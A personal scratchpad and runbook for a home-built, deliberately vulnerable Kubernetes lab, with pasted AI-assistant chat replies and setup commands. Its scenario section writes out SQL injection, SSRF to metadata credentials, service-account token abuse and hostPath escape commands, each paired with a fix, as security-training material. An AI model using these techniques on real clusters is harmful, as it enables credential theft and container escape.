

Hubble UI next time // we need cilium cni for it! 
For traffic visualization specifically, here's the status — **planned but not yet actually installed**:

**Kubeshark** — packet-level traffic viewer (see raw requests/responses). Script exists (`scripts/install-traffic-viz.sh`), never run.

**Hubble UI** — service map / live traffic graph. Needs Cilium as the cluster CNI, which your current `kind-goat` cluster doesn't have (it uses default kindnet). Needs a separate cluster.

Given what you just asked me a moment ago about "what did we achieve" — this is genuinely the last big piece missing. Want to knock it out now? I'd suggest this order:

**1. Kubeshark first** (works on your current cluster, no new infra needed):
```bash
cd ~/pr
./scripts/install-traffic-viz.sh
```

**2. Cilium + Hubble second** (needs a fresh cluster) — this is the bigger lift. Since your box is already sized for it (`t3.xlarge`), we'd:
- Create a second `kind` cluster with Cilium as CNI
- Redeploy the goat apps there (same manifests, different cluster)
- Get Hubble UI running for the live traffic graph
- That also unlocks Scenario 8 (the L7 CiliumNetworkPolicy you already have written in `cilium/`)

###########################################
###########################################


Good moment to zoom out. Here's the honest picture.

**What you actually built and proved, hands-on, this session:**

A working Kubernetes security lab — from scratch, deployed on real infrastructure you provisioned and control (EC2 + `kind`), not a tutorial you clicked through. You personally exploited SQL injection, exfiltrated secrets via a debug endpoint, pulled fake cloud credentials via SSRF, confirmed a pod's default token had cluster-admin, read *and wrote* to the actual node filesystem from inside a container, and watched a NetworkPolicy actually change what traffic gets through — all with your own hands on the keyboard, not someone narrating it at you. Then you layered Prometheus/Grafana/Falco on top and watched your own attacks show up as real alerts and metrics, including catching and fixing a false-positive in Falco's detection rules.

**What makes it not-generic:**

Most "vulnerable-by-design" training tools (DVWA, WebGoat, the actual OWASP Kubernetes Goat) are static — you download them, click through, done. What you have is different in a few ways:

- **It's your own codebase**, not someone else's black box — every Flask app, every YAML manifest, every Falco rule is something you can read, understand, and modify, because it's ~2,000 lines you (with my help) actually wrote
- **The observability stack is integrated from day one**, not bolted on — most vuln-lab writeups skip monitoring entirely; yours has the exploit-to-alert pipeline working end to end
- **It survived real infrastructure friction** — chart deprecations (Falco's `ebpf`→`modern_ebpf`), CNI limitations (kindnet not enforcing NetworkPolicy, which you were surprised it *did*), terminal quirks (tmux, paste-mangling) — the stuff that never shows up in a polished tutorial but is 80% of what "doing security work on real infra" actually feels like
- **It's cost-engineered**, not just functionally complete — the `start.sh`/`stop.sh` resize scripts mean this isn't a lab that quietly bills you $121/month while you're not using it

**What's genuinely unique to *this* build**, versus a generic clone: the honest teaching moment in Scenario 8's design (the L7 policy that *admits* it can't stop loopback SSRF, rather than pretending it does), and the fact that every failure along the way — the false Falco alert, the silently-broken NetworkPolicy assumption, the git push rejection — became a real lesson instead of getting papered over.

Want that framed up as an actual `ABOUT.md` or portfolio-style writeup in the repo — something you could point someone else to and say "here's what this is and why"?















#####################################
#####################################










cd ~/pr
cp .env.example .env
nano .env   # fill in DOCKERHUB_USERNAME, AWS_INSTANCE_ID, etc.
source .env



######################
./scripts/build-images.sh
./scripts/deploy.sh


#######################
mv setup-cluster.sh aws/setup-cluster.sh
chmod +x aws/setup-cluster.sh
./aws/setup-cluster.sh


#######################################
./scripts/deploy.sh



#####################################
sudo chown ubuntu:ubuntu aws/setup-cluster.sh scaffold.sh
chmod +x aws/setup-cluster.sh
./aws/setup-cluster.sh

#####################################
Confirmed — `metadata-service` still reachable instantly, API server blocked. Scenario 7 fully proven: the policy is correctly scoped, not just a blanket block.

Exit the pod:
```bash
exit
```

All 7 core scenarios done and hands-on verified. Here's where you stand:

| # | Scenario | Status |
|---|---|---|
| 1 | SQL injection | ✅ flag captured |
| 2 | Hardcoded secrets | ✅ visible in /debug |
| 3 | Debug endpoint leak | ✅ flag captured |
| 4 | SSRF to metadata | ✅ flag captured |
| 5 | Cluster-admin RBAC | ✅ confirmed via token |
| 6 | Privileged/hostPath escape | ✅ confirmed read+write |
| 7 | Flat network → policy fix | ✅ before/after proven |
| 8 | Cilium L7 policy | pending — needs separate cluster |

Given you've got real momentum, next best move is standing up **Prometheus/Grafana + Falco** so you can look back at everything that just happened as data — the login brute-force alert firing off your actual SQLi attempts, the SSRF hit counter, Falco flagging your shell exec into the privileged pod. It turns what you just did manually into something you can *see*.


####################################
cd ~/pr
./scripts/install-monitoring.sh      //grafana login!!!!!!!!change passwd!!!!!!!


####################################

./scripts/install-falco.sh  //install falco!!!!!!!
kubectl -n falco get pods  // helth?

The suppression worked exactly as intended — clean output, only your two real signals fired (`Exec into privileged goat pod` + `Terminal shell in container`), and the `falcosidekick-ui` mount spam is completely gone. Falco is now tuned and quiet except for actual events.

Where you stand: all 7 scenarios exploited hands-on, Prometheus + Grafana + Falco all deployed, Falco tuned to cut noise. Solid state to check in on.
####################################


Grafana:    http://localhost:3000
Prometheus: http://localhost:9090
jobs
kill %1 %2

##################################
kubectl -n monitoring port-forward svc/grafana 3000:80 &
kubectl -n monitoring port-forward svc/kube-prometheus-stack-prometheus 9090:9090 &
ssh -i <your-key> -L 3000:localhost:3000 -L 9090:localhost:9090 ubuntu@<your-ec2-ip>









######################################

kubectl -n monitoring port-forward svc/grafana 3000:80


~$ kubectl -n monitoring port-forward svc/grafana 3000:80  //grafana outside of // 3000 just on the ec2 box just do not close it! 
Forwarding from 127.0.0.1:3000 -> 3000
Forwarding from [::1]:3000 -> 3000



ssh -i some1 -L 3000:localhost:3000 ubuntu@54.198.18.69








######################################




















# Kubernetes Goat Lab (Custom Build)

A deliberately vulnerable Kubernetes environment for hands-on security
training. Inspired by the OWASP Kubernetes Goat project, built from scratch
for this lab with its own scenarios, plus a full observability + traffic
visualization stack layered on top.

> ⚠️ FOR ISOLATED LAB USE ONLY. Never deploy to a shared, internet-facing,
> or production cluster. Everything here is intentionally broken.

## What's included

| Layer | Tool | Purpose |
|---|---|---|
| Vulnerable apps | `vulnerable-web`, `metadata-service` | Exploitable targets (SQLi, SSRF, hardcoded secrets) |
| K8s misconfig | RBAC, privileged pods, hostPath | Cluster-level attack surface |
| Metrics | Prometheus + Grafana (kube-prometheus-stack) | See attack impact as it happens |
| Runtime detection | Falco | Alerts fire when you actually exploit something |
| Compliance | kube-bench | CIS benchmark report of the cluster |
| Traffic visualization | Kubeshark + Hubble UI | Watch the exploit traffic live |
| CI | GitHub Actions | Auto build + push images to DockerHub |

## Quick start

```bash
cp .env.example .env      # fill in DOCKERHUB_USERNAME
source .env

./scripts/build-images.sh
./scripts/push-images.sh          # optional, only if deploying from DockerHub
./scripts/deploy.sh
./scripts/install-monitoring.sh
./scripts/install-falco.sh
./scripts/install-traffic-viz.sh
```

Reset to a clean vulnerable state at any point:
```bash
./scripts/reset.sh
```

Add the runtime/compliance/traffic layers:
```bash
./scripts/run-kube-bench.sh        # CIS benchmark report
./scripts/install-traffic-viz.sh   # Kubeshark UI (packet-level)
# Hubble UI has CNI prerequisites - see traffic-viz/hubble-install.md
```

## Cost control (EC2)

If running this on your own EC2 instance rather than locally:
```bash
./aws/start.sh   # resizes up to RUNNING_INSTANCE_TYPE and boots the instance
# ... do your lab work ...
./aws/stop.sh    # stops it and resizes down to IDLE_INSTANCE_TYPE
```
See `aws/README.md` for one-time setup. This keeps you paying compute rates
only while actively using the box — storage cost is unaffected by instance
type or running state.

## CI (GitHub Actions)

`.github/workflows/build-push.yml` auto-builds and pushes both images to
DockerHub on every push to `main` that touches `docker/**`. Add these repo
secrets first:
- `DOCKERHUB_USERNAME`
- `DOCKERHUB_TOKEN` (a DockerHub access token, not your password)

See `SCENARIOS.md` for the full list of vulnerabilities and where to find
each flag. Each `docker/<service>/SOLUTIONS.md` has the exploit walkthrough
and the fix — don't open it until you've tried the scenario yourself.


















runbook
runbook
runbook
runbook









# kubernetes-goat-lab — Personal Runbook

Your own reference, built from the commands that actually worked (and the
mistakes that taught something) during setup. Organized by task, not by
chronology — look up what you need, not what happened when.

---

## 1. The core patterns (learn these shapes, not the literal strings)

Almost every command you'll ever run here fits one of these templates:

kubectl -n <namespace> <verb> <resource> <name>
  verbs: get, describe, logs, delete, exec, apply -f <file>

helm <install|upgrade> <release-name> <chart> -n <namespace> -f <values.yaml>

docker <build|push|images|ps> ...

If you forget the exact flag, `kubectl --help`, `kubectl exec --help`, etc.
are always faster than trying to recall from memory.

---

## 2. Environment setup (do this every new SSH session)

cd ~/pr
set -a; source .env; set +a      # or: source scripts/load-env.sh
kubectl config use-context kind-goat

Verify it worked:
echo $DOCKERHUB_USERNAME
kubectl cluster-info

---

## 3. Cluster & pod basics

kubectl -n kubernetes-goat get pods                 # status
kubectl -n kubernetes-goat get pods -o wide          # + node, IP
kubectl -n kubernetes-goat get svc                   # services + ports
kubectl -n kubernetes-goat logs <pod-name>           # app logs
kubectl -n kubernetes-goat describe pod <pod-name>   # why is it stuck?
kubectl -n kubernetes-goat delete pod --all          # force recreate all
kubectl get pods -A                                  # everything, every ns

Get a shell in a pod:
kubectl -n kubernetes-goat exec -it deploy/vulnerable-web -- sh

Note: this image has no curl. Use python3 -c "..." with urllib.request instead.

Port-forward a service:
kubectl -n kubernetes-goat port-forward svc/vulnerable-web 5000:5000 &
kubectl -n kubernetes-goat port-forward svc/metadata-service 5001:5001 &

The & backgrounds it. jobs to check. kill %1 to stop one. pkill -f port-forward for all.

---

## 4. The 7 scenarios

### Scenario 1: SQL injection login bypass
curl -X POST http://localhost:5000/login \
  -d "username=admin' -- " -d "password=anything"
Fix: parameterized queries.

### Scenario 2: Hardcoded secrets
curl http://localhost:5000/debug
Fix: inject via k8s Secret, never bake into image/source.

### Scenario 3: Debug endpoint env leak
curl http://localhost:5000/debug
Fix: remove introspection endpoints before shipping.

### Scenario 4: SSRF to metadata service
curl "http://localhost:5001/fetch?url=http://localhost:5001/internal/latest/meta-data/iam/security-credentials"
Fix: allow-list outbound destinations; block link-local/internal ranges.

### Scenario 5: Cluster-admin RBAC
kubectl -n kubernetes-goat exec -it deploy/vulnerable-web -- sh
Then inside the pod:
python3 -c "
import urllib.request, ssl
token = open('/var/run/secrets/kubernetes.io/serviceaccount/token').read()
ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
req = urllib.request.Request(
    'https://kubernetes.default.svc/api/v1/namespaces',
    headers={'Authorization': f'Bearer {token}'}
)
print(urllib.request.urlopen(req, context=ctx).read()[:500])
"
A real namespace list back = this pod's identity is cluster-admin.
Fix: never bind default SA to cluster-admin; scope RBAC per-workload.

### Scenario 6: Privileged pod + hostPath escape
kubectl -n kubernetes-goat exec -it deploy/vulnerable-web -- sh
Inside:
cat /host/etc/os-release          # different OS than container = proof
echo test > /host/etc/proof.txt   # write proof
cat /host/etc/proof.txt
(chroot /host sh 4may fail on nested-container "nodes" like kind — a kind
quirk, not a fix; the read/write proof above is sufficient.)
Fix: never combine privileged: true with hostPath mount of /.

### Scenario 7: Flat network → NetworkPolicy fix
Before the fix:
python3 -c "import urllib.request; print(urllib.request.urlopen('https://kubernetes.default.svc', timeout=5).read()[:200])"
Apply the fix:
kubectl apply -f k8s-manifests/network-policy-fixed.yaml
Re-run — should now time out. Confirm allowed traffic still works:
python3 -c "import urllib.request; print(urllib.request.urlopen('http://metadata-service:5001/', timeout=3).read())"

---

## 5. Monitoring stack

Install (one-time per cluster):
./scripts/install-monitoring.sh
./scripts/install-falco.sh

Access:
kubectl -n monitoring port-forward svc/grafana 3000:80 &
kubectl -n monitoring port-forward svc/kube-prometheus-stack-prometheus 9090:9090 &
Then tunnel both ports from your device:
http://localhost:3000   (Grafana: admin / <your GRAFANA_ADMIN_PASSWORD>)
http://localhost:9090   (Prometheus — check /targets to debug scrape issues)

Falco logs:
kubectl -n falco get pods
kubectl -n falco logs -l app.kubernetes.io/name=falco -f
kubectl -n falco logs -l app.kubernetes.io/name=falco --since=5m

Update config after editing a values file:
helm upgrade falco falcosecurity/falco --namespace falco -f falco/falco-values.yaml

Check what's installed:
helm list -A

---

## 6. SSH tunneling

On the EC2 box — keep port-forwards running (background).
From your device — one connection, both tunnels:
ssh -i <your-key> -L 3000:localhost:3000 -L 9090:localhost:9090 ubuntu@<ec2-ip>

---

## 7. tmux (running two things at once)

tmux new -s <session-name>
Ctrl+B  then  %          # split vertically
Ctrl+B  then  "          # split horizontally
Ctrl+B  then  arrow key  # switch panes
Ctrl+B  then  D          # detach
tmux attach -t <session-name>
tmux ls

---

## 8. EC2 cost control

./aws/start.sh    # resize up, boot, print SSH cmd
./aws/stop.sh     # stop, resize down
Storage cost is unaffected by instance type or running state — only
compute billing stops. Always run stop.sh when done.

---

## 9. Docker & images

./scripts/build-images.sh
./scripts/push-images.sh
docker images
docker system prune -a

If ImagePullBackOff:
kind load docker-image <image>:<tag> --name goat
kubectl -n kubernetes-goat delete pod --all

---

## 10. Git

git status
git add .
git commit -m "message"
git push -u origin main
.env is gitignored automatically. .env.example (template) is tracked.

Workflow-scope push rejection: GitHub PAT needs workflow scope
(Settings → Developer settings → Personal access tokens → edit → check workflow).

---

## 11. Full reset

./scripts/reset.sh          # destroy + redeploy the goat namespace
./scaffold.sh --force       # regenerate every project file from scratch

---

## 12. Things that went sideways (and the fix)

| Symptom | Cause | Fix |
|---|---|---|
| var unset after source .env | plain source doesn't export to subprocesses | set -a; source .env; set +a |
| chmod: Operation not permitted | file owned by root (from sudo) | sudo chown $USER:$USER <file> |
| run script.sh: command not found | missing ./ prefix | ./script.sh or bash script.sh |
| Falco driver.kind=ebpf rejected | chart renamed drivers | driver.kind: modern_ebpf |
| chroot /host sh fails | kind nodes are nested containers | use read/write proof instead |
| NetworkPolicy seemingly not enforced | assumed kindnet doesn't support it | it does here — always verify, don't assume |
| git push rejected on workflow file | PAT missing workflow scope | add scope, or drop file from that push |
| Terminal commands merging when pasted | multi-line paste + slow terminal | run one command at a time |
